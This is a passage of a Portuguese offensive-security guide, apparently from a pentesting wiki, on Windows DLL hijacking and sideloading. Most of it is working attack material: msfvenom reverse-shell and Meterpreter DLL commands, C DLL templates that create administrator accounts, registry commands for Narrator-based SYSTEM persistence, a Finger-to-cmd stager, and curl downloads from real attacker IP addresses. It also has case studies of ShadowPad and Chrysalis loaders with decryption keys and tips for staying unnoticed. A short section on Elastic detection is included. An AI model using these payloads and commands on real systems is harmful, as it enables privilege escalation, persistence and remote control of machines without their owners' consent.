- Estágio 2: copia-os para uma pasta **de atualização do AppData** convincente, renomeia o hospedeiro para algo como `update.exe` e o reinicia por meio de uma **tarefa agendada**.
- Estágio 3: verifica o contexto de execução (por exemplo, se o processo pai esperado é `svchost.exe`, iniciado pelo Agendador de Tarefas) antes de carregar a DLL/exportação final do RAT.

Ideias de busca:
- **Executáveis .NET** assinados ou legítimos de outra forma, executados junto de arquivos **`.config`** suspeitos em locais graváveis pelo usuário.
- Arquivos `.config` contendo **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** ou **`etwEnable enabled="false"`**.
- Tarefas agendadas que reiniciam binários de atualização renomeados a partir de **`%LOCALAPPDATA%`** ou de diretórios específicos do aplicativo, como `\bin\update\`.
- Cadeias de processos pai/filho em que uma tarefa agendada inicia um hospedeiro .NET confiável que carrega imediatamente assemblies não fornecidos pelo fabricante a partir do próprio diretório.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Exceções à ordem de pesquisa de DLL conforme a documentação do Windows

Algumas exceções à ordem padrão de pesquisa de DLLs estão documentadas no Windows:

- Quando é encontrado um **DLL com o mesmo nome de outro já carregado na memória** , o sistema ignora a pesquisa usual. Em vez disso, verifica se há redirecionamento e um manifesto antes de recorrer à DLL já carregada na memória. **Nesse cenário, o sistema não pesquisa a DLL**.
- Nos casos em que a DLL é reconhecida como uma **DLL conhecida** para a versão atual do Windows, o sistema usa sua versão da DLL conhecida, junto com quaisquer DLLs das quais ela dependa, **sem realizar a pesquisa**. A chave do Registro **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** contém uma lista dessas DLLs conhecidas.
- Se uma **DLL tiver dependências**, a pesquisa dessas DLLs dependentes é realizada como se elas fossem especificadas apenas por seus **nomes de módulo**, independentemente de a DLL inicial ter sido identificada por um caminho completo.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Escalonamento de privilégios

**Requisitos**:

- Identifique um processo que opere ou venha a operar com **privilégios diferentes** (movimentação horizontal ou lateral) e ao qual **falte uma DLL**.
- Verifique se há **permissão de gravação** em qualquer **diretório** no qual a **DLL** será **procurada**. Esse local pode ser o diretório do executável ou um diretório no caminho do sistema.

Esses pré-requisitos são incomuns por padrão: executáveis privilegiados normalmente não têm dependências de DLL ausentes, e usuários padrão geralmente não podem gravar em diretórios do caminho de pesquisa do sistema. Ainda assim, ambientes mal configurados podem apresentar ambas as condições.\
Se os requisitos forem atendidos, consulte o projeto [UACME](https://github.com/hfiref0x/UACME). Embora seu principal objetivo seja contornar o UAC, ele contém PoCs de sequestro de DLL para versões específicas do Windows, que muitas vezes podem ser adaptadas ao diretório gravável que você encontrou.

Observe que você pode **verificar suas permissões em uma pasta** executando:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

E **verificar as permissões de todas as pastas em PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Você também pode verificar as importações de um executável e as exportações de uma DLL com:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Para obter um guia completo sobre como **explorar o sequestro de DLL para escalonar privilégios** com permissões de gravação em uma **pasta do caminho do sistema** , consulte:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Ferramentas automatizadas

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)verificará se você tem permissões de gravação em alguma pasta dentro do PATH do sistema.\
Outras ferramentas automatizadas interessantes para detectar essa vulnerabilidade são as **funções do PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ e _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Exemplo

Se você encontrar um cenário explorável, um dos fatores mais importantes para explorá-lo com sucesso será **criar uma DLL que exporte pelo menos todas as funções que o executável importará dela**. De qualquer forma, observe que o sequestro de DLL é útil para [escalonar de nível de integridade Médio para Alto **(contornando o UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) ou de[ **Alto para SYSTEM**](../index.html#from-high-integrity-to-system). Você pode encontrar um exemplo de **como criar uma DLL válida** neste estudo sobre sequestro de DLL, voltado à execução por sequestro de DLL: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Além disso, na **próxima seção** você encontrará alguns **códigos básicos de DLL** que podem ser úteis como **modelos** ou para criar uma **DLL com funções não obrigatórias exportadas**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Criação e compilação de DLLs**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Proxificação de DLL**

Basicamente, um **proxy de DLL** é uma DLL capaz de **executar seu código malicioso quando carregada** , mas também de **expor** e **funcionar** como **esperado** **repassando todas as chamadas para a biblioteca real**.

Com a ferramenta [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) ou [**Spartacus**](https://github.com/Accenture/Spartacus), você pode **indicar um executável e selecionar a biblioteca** que deseja proxificar e **gerar uma DLL proxificada** ou **indicar a DLL** e **gerar uma DLL proxificada**.

### **Meterpreter**

**Obter shell reversa (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Obter um Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Criar um usuário (x86; não encontrei uma versão x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Seu próprio código

Em muitos casos, a DLL compilada precisa **exportar todas as funções importadas pelo processo vítima**. Se uma exportação necessária estiver ausente, o binário não poderá resolvê-la e o exploit falhará.

<details>
<summary>Modelo de DLL em C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Exemplo de DLL em C++ com criação de usuário</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL alternativa em C com entrada de thread</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT com inicialização acionada por exportação

Uma **biblioteca compartilhada .NET NativeAOT autocontida** pode ser usada como a DLL nativa implantada, sem implementar um `DllMain` explícito. Exporte métodos estáticos de C# com `[UnmanagedCallersOnly(EntryPoint = "...")]`; quando o host nativo chama um desses pontos de entrada gerados pelo compilador, o NativeAOT inicializa o módulo e um método `[ModuleInitializer]` é executado antes do corpo do método C# exportado. A saída não requer uma instalação separada do runtime do .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

A DLL ainda precisa dos **nomes de exportação e das assinaturas compatíveis com a ABI** que o host selecionado realmente invoca. Stubs mínimos podem ser suficientes para acionar a inicialização, mas exportações ausentes podem impedir o carregamento, e uma assinatura incorreta pode corromper a chamada. Liste as importações do host e valide o resultado com `dumpbin /exports payload.dll` antes de renomear a saída para o nome da dependência esperado pelo host.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL exportada NativeAOT mínima</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Configure o projeto como uma biblioteca compartilhada nativa autônoma do Windows:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Coloque a DLL renomeada ao lado do executável vulnerável copiado e inicie o host pelo caminho de código que chama a exportação compatível. Essa abordagem com inicializador evita colocar trabalho complexo diretamente em `DllMain`, mas as precondições do sideload permanecem inalteradas: o carregador deve resolver a dependência pelo nome, selecionar o diretório do aplicativo, e não atendê-la primeiro por meio de KnownDLLs, um módulo já carregado, redirecionamento SxS ou sinalizadores `LOAD_LIBRARY_SEARCH_*` restritos.<sup>[[26]](#references)[[30]](#references)</sup>

Para ver modelos nativos convencionais, consulte [Payloads C para Windows](../windows-c-payloads.md). Um primeiro estágio carregado por sideload pode posteriormente realizar [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), mas essa é uma técnica de injeção separada, não parte da resolução de DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Detecção: carregamentos de bibliotecas com DLL disfarçada

O Elastic Defend 9.5.0 enriquece um evento de carregamento de biblioteca com `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` quando o arquivo carregado não é assinado pela Microsoft e seu nome de arquivo coincide com o inventário em cache da Elastic de nomes de DLLs do Windows/sistema. Isso transfere o inventário de nomes de arquivo e a análise do local do sistema e da assinatura para o sensor do endpoint; assim, o EQL principal pode ser reduzido a:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Trate o enriquecimento como um indicador de alto valor para investigação, não como prova por si só. Aumente a confiança quando um host assinado carrega a DLL de seu próprio diretório **gravável pelo usuário** , a DLL não tem assinatura/não é confiável e `dll.Ext.relative_file_creation_time` indica que ela foi criada pouco antes do carregamento. Restrinja as exclusões à combinação exata de publicador + processo host + caminho de instalação; não suprima globalmente um nome de DLL coincidente, pois instaladores e aplicativos legítimos podem distribuir bibliotecas privadas com nomes semelhantes aos de bibliotecas do sistema.<sup>[[26]](#references)</sup>

Em sensores sem esse enriquecimento, aproxime o comportamento correlacionando um nome de DLL coincidente com um caminho de carregamento não pertencente ao sistema, uma assinatura da Microsoft ausente/não confiável e um curto intervalo entre a criação do arquivo e seu carregamento. Isso exige um inventário de nomes de DLLs mantido e exclusões restritas para `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` e outros caminhos de implantação aprovados.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Estudo de caso: sequestro da DLL de localização do Narrator OneCore TTS (acessibilidade/tecnologias assistivas)

O Windows Narrator.exe ainda procura, ao iniciar, uma DLL de localização previsível e específica do idioma, que pode ser sequestrada para execução arbitrária de código e persistência.<sup>[[7]](#references)</sup>

Fatos principais
- Caminho de busca (compilações atuais): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Caminho legado (compilações antigas): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Se houver uma DLL gravável controlada pelo atacante no caminho do OneCore, ela será carregada e `DllMain(DLL_PROCESS_ATTACH)` será executado. Não são necessárias exportações.

Investigação com Procmon
- Filtro: `Process Name is Narrator.exe` e `Operation is Load Image` ou `CreateFile`.
- Inicie o Narrator e observe a tentativa de carregamento do caminho acima.

DLL mínima
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Silêncio operacional (OPSEC)
- Um sequestro ingênuo falará/destacará a interface do usuário. Para agir sem chamar atenção, ao anexar, enumere as threads do Narrator, abra a thread principal (`OpenThread(THREAD_SUSPEND_RESUME)`) e `SuspendThread`; continue na sua própria thread. Consulte o PoC para ver o código completo.<sup>[[8]](#references)</sup>

Acionamento e persistência por meio da configuração de Acessibilidade
- Contexto do usuário (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SISTEMA (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Com a configuração acima, iniciar o Narrator carrega a DLL implantada. Na área de trabalho segura (tela de logon), pressione CTRL+WIN+ENTER para iniciar o Narrator; sua DLL é executada como SYSTEM na área de trabalho segura.

Execução como SYSTEM acionada por RDP (movimentação lateral)
- Permitir a camada de segurança RDP clássica: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Conecte-se ao host via RDP e, na tela de logon, pressione CTRL+WIN+ENTER para iniciar o Narrator; sua DLL é executada como SYSTEM na área de trabalho segura.
- A execução é interrompida quando a sessão RDP é encerrada — injete/migre rapidamente.

Traga sua própria ferramenta de Acessibilidade (BYOA)
- Você pode clonar uma entrada do Registro de uma ferramenta de Acessibilidade (AT) integrada (por exemplo, CursorIndicator), editá-la para apontar para um binário/DLL arbitrário, importá-la e, em seguida, definir `configuration` com o nome dessa AT. Isso permite a execução de código arbitrário por meio da estrutura de Acessibilidade.

Observações
- Gravar em `%windir%\System32` e alterar valores HKLM exige direitos de administrador.
- Toda a lógica do payload pode ficar em `DLL_PROCESS_ATTACH`; não são necessárias exportações.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Estudo de caso: CVE-2025-1729 — elevação de privilégios usando TPQMAssistant.exe

Este caso demonstra o **sequestro fantasma de DLL** no TrackPoint Quick Menu da Lenovo (`TPQMAssistant.exe`), registrado como **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Detalhes da vulnerabilidade

- **Componente**: `TPQMAssistant.exe`, localizado em `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Tarefa agendada**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` é executada diariamente às 9h30 no contexto do usuário conectado.
- **Permissões do diretório**: Gravável por `CREATOR OWNER`, permitindo que usuários locais depositem arquivos arbitrários.
- **Comportamento de pesquisa de DLL**: Tenta carregar `hostfxr.dll` primeiro do diretório de trabalho e registra "NAME NOT FOUND" se o arquivo estiver ausente, indicando precedência da pesquisa no diretório local.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementação da exploração

Um invasor pode colocar um stub malicioso de `hostfxr.dll` no mesmo diretório, explorando a ausência da DLL para obter execução de código no contexto do usuário:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Fluxo de ataque

1. Como usuário padrão, coloque `hostfxr.dll` em `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Aguarde a execução da tarefa agendada às 9h30 no contexto do usuário atual.
3. Se um administrador estiver conectado quando a tarefa for executada, a DLL maliciosa será executada na sessão do administrador com integridade média.
4. Encadeie técnicas padrão de bypass do UAC para elevar de integridade média a privilégios de SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Estudo de caso: dropper de CustomAction do MSI + carregamento lateral de DLL por meio de host assinado (wsc_proxy.exe)

Atores de ameaças frequentemente combinam droppers baseados em MSI com carregamento lateral de DLL para executar payloads em um processo confiável e assinado.<sup>[[10]](#references)</sup>

Visão geral da cadeia
- O usuário baixa o MSI. Uma CustomAction é executada silenciosamente durante a instalação pela interface gráfica (por exemplo, LaunchApplication ou uma ação VBScript), reconstruindo o próximo estágio a partir de recursos incorporados.
- O dropper grava um EXE legítimo e assinado e uma DLL maliciosa no mesmo diretório (exemplo de par: wsc_proxy.exe assinado pela Avast + wsc.dll controlada pelo atacante).
- Quando o EXE assinado é iniciado, a ordem de pesquisa de DLL do Windows carrega primeiro wsc.dll do diretório de trabalho, executando o código do atacante em um processo pai assinado (ATT&CK T1574.001).

Análise de MSI (o que procurar)
- Tabela CustomAction:
  - Procure entradas que executem arquivos executáveis ou VBScript. Exemplo de padrão suspeito: LaunchApplication executando um arquivo incorporado em segundo plano.
  - No Orca (Microsoft Orca.exe), inspecione as tabelas CustomAction, InstallExecuteSequence e Binary.
- Payloads incorporados/divididos no CAB do MSI:
  - Extração administrativa: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Ou use lessmsi: lessmsi x package.msi C:\out
  - Procure vários fragmentos pequenos que são concatenados e descriptografados por uma CustomAction do VBScript. Fluxo comum:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Carregamento lateral prático com wsc_proxy.exe
- Coloque estes dois arquivos na mesma pasta:
  - wsc_proxy.exe: host legítimo e assinado (Avast). O processo tenta carregar wsc.dll pelo nome a partir do próprio diretório.
  - wsc.dll: DLL do atacante. Se não forem necessárias exportações específicas, DllMain pode ser suficiente; caso contrário, crie uma DLL proxy e encaminhe as exportações necessárias para a biblioteca genuína enquanto executa o payload em DllMain.
- Crie um payload mínimo de DLL:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Para atender aos requisitos de exportação, use uma estrutura de proxy (por exemplo, DLLirant/Spartacus) para gerar uma DLL de encaminhamento que também execute seu payload.

- Essa técnica depende da resolução de nomes de DLL pelo binário hospedeiro. Se o hospedeiro usar caminhos absolutos ou sinalizadores de carregamento seguro (por exemplo, LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), o sequestro poderá falhar.
- KnownDLLs, SxS e exportações encaminhadas podem influenciar a precedência e devem ser considerados na seleção do binário hospedeiro e do conjunto de exportações.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Tríades assinadas + payloads criptografados (estudo de caso do ShadowPad)

A Check Point descreveu como o Ink Dragon implanta o ShadowPad usando uma **tríade de três arquivos** para se camuflar entre softwares legítimos e manter o payload principal criptografado no disco:<sup>[[12]](#references)</sup>

1. **EXE hospedeiro assinado** – fornecedores como AMD, Realtek ou NVIDIA são usados indevidamente (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Os atacantes renomeiam o executável para que pareça um binário do Windows (por exemplo, `conhost.exe`), mas a assinatura Authenticode permanece válida.
2. **DLL carregadora maliciosa** – colocada ao lado do EXE com um nome esperado (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). A DLL geralmente é um binário MFC ofuscado com o framework ScatterBrain; sua única função é localizar o blob criptografado, descriptografá-lo e mapear o ShadowPad de forma reflexiva.
3. **Blob de payload criptografado** – geralmente armazenado como `<name>.tmp` no mesmo diretório. Depois de mapear na memória o payload descriptografado, o carregador exclui o arquivo TMP para destruir evidências forenses.

Notas sobre técnicas operacionais:

* Renomear o EXE assinado (mantendo o `OriginalFileName` original no cabeçalho PE) permite que ele se passe por um binário do Windows e ainda retenha a assinatura do fornecedor. Portanto, reproduza o hábito do Ink Dragon de deixar binários com aparência de `conhost.exe`, que na verdade são utilitários da AMD/NVIDIA.
* Como o executável continua sendo confiável, a maioria dos controles de lista de permissões só exige que sua DLL maliciosa fique ao lado dele. Concentre-se em personalizar a DLL carregadora; normalmente, o processo pai assinado pode ser executado sem alterações.
* O descriptografador do ShadowPad espera que o blob TMP esteja ao lado do carregador e seja gravável, para que possa zerar o arquivo após o mapeamento. Mantenha o diretório gravável até o carregamento do payload; depois que estiver na memória, o arquivo TMP poderá ser excluído com segurança por motivos de OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Payload incorporado em um host de sideload modificado

Ao contrário de um layout de sideload com um blob criptografado separado, esta variante armazena shellcode criptografado por XOR **dentro de um executável host modificado**. Quando o executável carrega por sideload a DLL do loader adjacente, a DLL lê e descriptografa esse estágio incorporado e o executa na memória. Ambos os arquivos são necessários: substituir o executável modificado por uma cópia não modificada remove o estágio incorporado. Não presuma que o host mantém sua assinatura ou hash originais.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Stager LOLBAS + cadeia de sideloading de arquivo compactado em etapas (finger → tar/curl → WMI)

Os operadores combinam o sideloading de DLL com LOLBAS para que o único artefato personalizado no disco seja a DLL maliciosa ao lado do EXE confiável:<sup>[[1]](#references)</sup>

- **Carregador de comandos remotos (Finger):** O PowerShell oculto inicia `cmd.exe /c`, busca comandos em um servidor Finger e os encaminha para `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` busca texto via TCP/79; `| cmd` executa a resposta do servidor, permitindo que os operadores alternem o segundo estágio no servidor.

- **Download/extração integrados:** Baixe um arquivo compactado com uma extensão inofensiva, descompacte-o e prepare o alvo de sideloading e a DLL em uma pasta aleatória de `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` oculta o progresso e segue redirecionamentos; `tar -xf` usa o tar integrado ao Windows.

- **Inicialização via WMI/CIM:** Inicie o EXE via WMI para que a telemetria mostre um processo criado pelo CIM enquanto ele carrega a DLL colocada junto:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Funciona com binários que dão preferência a DLLs locais (por exemplo, `intelbq.exe`, `nearby_share.exe`); o payload (por exemplo, Remcos) é executado sob o nome confiável.

- **Caça a ameaças:** Gere um alerta para `forfiles` quando `/p`, `/m` e `/c` aparecerem juntos; isso é incomum fora de scripts administrativos.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Estudo de caso: dropper NSIS + sideloading do Bitdefender Submission Wizard (Chrysalis)

Uma intrusão recente do Lotus Blossom abusou de uma cadeia de atualização confiável para distribuir um dropper compactado com NSIS que preparou um sideloading de DLL e payloads totalmente em memória.<sup>[[13]](#references)</sup>

Fluxo das técnicas operacionais
- `update.exe` (NSIS) cria `%AppData%\Bluetooth`, marca-o como **HIDDEN**, deposita um Bitdefender Submission Wizard renomeado, `BluetoothService.exe`, uma DLL maliciosa, `log.dll`, e um blob criptografado, `BluetoothService`, e então inicia o EXE.
- O EXE hospedeiro importa `log.dll` e chama `LogInit`/`LogWrite`. `LogInit` carrega o blob via mmap; `LogWrite` descriptografa-o com um fluxo personalizado baseado em LCG (constantes **0x19660D** / **0x3C6EF35F**, material da chave derivado de um hash anterior), sobrescreve o buffer com shellcode em texto simples, libera temporários e salta para ele.
- Para evitar uma IAT, o carregador resolve APIs fazendo hash dos nomes de exportação com **base FNV-1a 0x811C9DC5 + primo 0x1000193**, depois aplica uma avalanche no estilo Murmur (**0x85EBCA6B**) e compara com hashes de destino com salt.

Shellcode principal (Chrysalis)
- Descriptografa um módulo principal semelhante a PE repetindo adição/XOR/subtração com a chave `gQ2JR&9;` em cinco passagens e, em seguida, carrega dinamicamente `Kernel32.dll` → `GetProcAddress` para concluir a resolução das importações.
- Reconstrói strings de nomes de DLL em tempo de execução por meio de transformações de rotação de bits/XOR por caractere e, em seguida, carrega `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Usa um segundo resolvedor que percorre a **PEB → InMemoryOrderModuleList**, analisa cada tabela de exportação em blocos de 4 bytes com mistura no estilo Murmur e só recorre a `GetProcAddress` se o hash não for encontrado.

Configuração incorporada e C2
- A configuração fica dentro do arquivo `BluetoothService` descartado, no **deslocamento 0x30808** (tamanho **0x980**), e é descriptografada com RC4 usando a chave `qwhvb^435h&*7`, revelando a URL C2 e o User-Agent.
- Os beacons montam um perfil de host delimitado por pontos, acrescentam a tag `4Q` e, em seguida, criptografam com RC4 usando a chave `vAuig34%^325hGV` antes de chamar `HttpSendRequestA` por HTTPS. As respostas são descriptografadas com RC4 e encaminhadas por uma seleção de tags (`4T` shell, `4V` execução de processo, `4W/4X` gravação de arquivo, `4Y` leitura/exfiltração, `4\\` desinstalação, `4` enumeração de unidades/arquivos + casos de transferência em blocos).
- O modo de execução é controlado por argumentos da CLI: sem argumentos = instalar persistência (serviço/chave Run) apontando para `-i`; `-i` reinicia o próprio processo com `-k`; `-k` ignora a instalação e executa a carga útil.

Carregador alternativo observado
- A mesma intrusão instalou o Tiny C Compiler e executou `svchost.exe -nostdlib -run conf.c` de `C:\ProgramData\USOShared\`, com `libtcc.dll` ao lado. O código-fonte C fornecido pelo atacante incorporava shellcode, era compilado e executado na memória sem gravar um PE no disco. Reproduza com:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Esta etapa de compilação e execução baseada em TCC importava `Wininet.dll` em tempo de execução e obtinha um shellcode de segundo estágio de uma URL codificada, oferecendo um carregador flexível que se disfarça de execução do compilador.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading de host assinado com proxy de exportações + suspensão de thread do host

Algumas cadeias de sideloading de DLL acrescentam **engenharia de estabilidade** para manter o host legítimo ativo tempo suficiente para carregar os estágios seguintes sem problemas, em vez de travar após o carregamento da DLL maliciosa.<sup>[[11]](#references)</sup>

Padrão observado
- Coloque um EXE confiável ao lado de uma DLL maliciosa usando o nome de dependência esperado, como `version.dll`.
- A DLL maliciosa **faz proxy de todas as exportações esperadas** para a DLL real do sistema (por exemplo, `%SystemRoot%\\System32\\version.dll`), para que a resolução de importações continue funcionando e o processo host permaneça operacional.
- Após o carregamento, a DLL maliciosa **aplica um patch ao ponto de entrada do host** para que a thread principal entre em um loop infinito de `Sleep`, em vez de encerrar ou executar caminhos de código que terminariam o processo.
- Uma nova thread executa o trabalho malicioso de fato: descriptografa o nome ou caminho da DLL do estágio seguinte (RC4/XOR são comuns) e, em seguida, inicia-a com `LoadLibrary`.

Por que isso importa
- O proxy normal de DLL preserva a compatibilidade da API, mas não garante que o host permaneça ativo tempo suficiente para os estágios seguintes.
- Colocar a thread principal em `Sleep(INFINITE)` é uma maneira simples de manter o processo assinado residente enquanto o carregador realiza a descriptografia, o staging ou a inicialização da rede em uma thread de trabalho.
